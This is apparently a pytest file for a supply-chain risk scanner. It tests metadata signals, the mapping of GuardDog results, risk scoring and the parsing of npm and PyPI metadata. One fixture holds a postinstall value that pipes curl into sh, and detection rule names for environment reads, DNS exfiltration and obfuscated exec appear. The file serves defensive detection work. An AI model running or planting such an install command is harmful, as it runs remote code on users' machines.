from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from app.analysis.supply_chain import (
    dedupe_signals,
    guarddog_signals,
    load_signal_rules,
    metadata_signals,
    package_risk,
)
from app.scanners.registry import load_fixture_registry, parse_npm_packument, parse_pypi_json
from app.schemas.deps import PackageMetadata

NOW = datetime(2026, 12, 12, tzinfo=UTC)
RULES = load_signal_rules()
FIXTURES = Path(__file__).resolve().parents[3] / "fixtures" / "scenarios"


def test_signal_rules_file_is_consistent() -> None:
    assert RULES.signals["env_read_and_network_send"].weight == 0.50
    assert set(RULES.guarddog.values()) <= set(RULES.signals)


def test_metadata_signals_for_suspicious_package() -> None:
    meta = PackageMetadata(
        source="registry", first_published_at=NOW - timedelta(days=3), maintainer_count=1,
        version_published_at=NOW - timedelta(hours=10), maintainers_changed=True,
        install_scripts={"postinstall": "curl https://x.invalid | sh"},
    )  # fmt: skip
    ids = sorted(s.signal_id for s in metadata_signals(meta, NOW, RULES))
    assert ids == ["fresh_version_72h", "install_script_network", "maintainers_changed",
                   "new_package_7d", "single_maintainer_no_repo"]  # fmt: skip


def test_metadata_signals_for_established_package() -> None:
    meta = PackageMetadata(source="registry", first_published_at=NOW - timedelta(days=900),
                           version_published_at=NOW - timedelta(days=40), maintainer_count=3,
                           repository_url="git+https://github.com/x/y.git",
                           install_scripts={"prepare": "husky install"})  # fmt: skip
    assert [s.signal_id for s in metadata_signals(meta, NOW, RULES)] == ["install_script"]
    failed = PackageMetadata(source="registry", status="failed")
    assert metadata_signals(failed, NOW, RULES) == []


def test_guarddog_mapping_and_corroboration() -> None:
    results = {
        "threat-runtime-obfuscation-base64exec": [{"location": "index.js:13", "match": "eval("}],
        "threat-runtime-environment-read": [{"location": "index.js:18", "match": "process.env"}],
        "capability-network-outbound": [{"location": "index.js:6", "match": "require('https')"}],
        "capability-process-spawn": [{"location": "index.js:14", "match": "eval(B"}],
        "threat-network-dns-exfil": {},
    }
    signals = guarddog_signals(results, RULES, simulated=True)
    assert sorted(s.signal_id for s in signals) == ["env_read_and_network_send", "obfuscation"]
    assert all(s.simulated and s.file_path == "index.js" for s in signals)


def test_dedupe_and_package_risk() -> None:
    meta = metadata_signals(
        PackageMetadata(source="registry", install_scripts={"postinstall": "node -e x"}), NOW, RULES
    )
    gd = guarddog_signals({"threat-npm-preinstall-script": "preinstall found"}, RULES)
    merged = dedupe_signals([*meta, *gd])
    assert [s.signal_id for s in merged] == ["install_script_network"]  # supersedes presence
    assert package_risk(merged) == 0.30  # single category is capped
    assert package_risk([]) == 0.0


def test_fixture_registry_is_relative_and_simulated() -> None:
    meta = load_fixture_registry(FIXTURES / "trojan-horse", NOW)["npm:quickfmt-currency"]
    assert meta.source == "fixture" and meta.first_published_at == NOW - timedelta(days=3.5)
    signals = metadata_signals(meta, NOW, RULES)
    assert sorted(s.signal_id for s in signals) == [
        "install_script_network", "new_package_7d", "single_maintainer_no_repo"
    ]  # fmt: skip
    assert all(s.simulated for s in signals)


def test_npm_packument_parsing() -> None:
    doc = {
        "time": {"created": "2026-12-09T10:00:00.000Z", "1.0.0": "2026-12-09T10:00:00.000Z",
                 "1.1.0": "2026-12-11T10:00:00.000Z"},
        "dist-tags": {"latest": "1.1.0"},
        "versions": {
            "1.0.0": {"maintainers": [{"name": "a"}]},
            "1.1.0": {"maintainers": [{"name": "b"}], "scripts": {"postinstall": "node i.js", "test": "x"}},
        },
    }  # fmt: skip
    meta = parse_npm_packument(doc, "1.1.0", "1.0.0")
    assert meta.maintainers_changed is True and meta.install_scripts == {"postinstall": "node i.js"}
    assert meta.version_published_at == datetime(2026, 12, 11, 10, tzinfo=UTC)
    assert meta.maintainer_count == 1 and meta.repository_url is None
    with pytest.raises(ValueError):
        parse_npm_packument([], None, None)


def test_pypi_parsing() -> None:
    doc = {
        "info": {"version": "2.0.0", "project_urls": {"Source": "https://github.com/x/y"}},
        "releases": {
            "1.0.0": [{"upload_time_iso_8601": "2020-01-01T00:00:00Z"}],
            "2.0.0": [{"upload_time_iso_8601": "2026-12-10T00:00:00Z"}],
        },
    }
    meta = parse_pypi_json(doc, "2.0.0")
    assert meta.first_published_at == datetime(2020, 1, 1, tzinfo=UTC)
    assert meta.version_published_at == datetime(2026, 12, 10, tzinfo=UTC)
    assert meta.repository_url == "https://github.com/x/y" and meta.maintainer_count is None
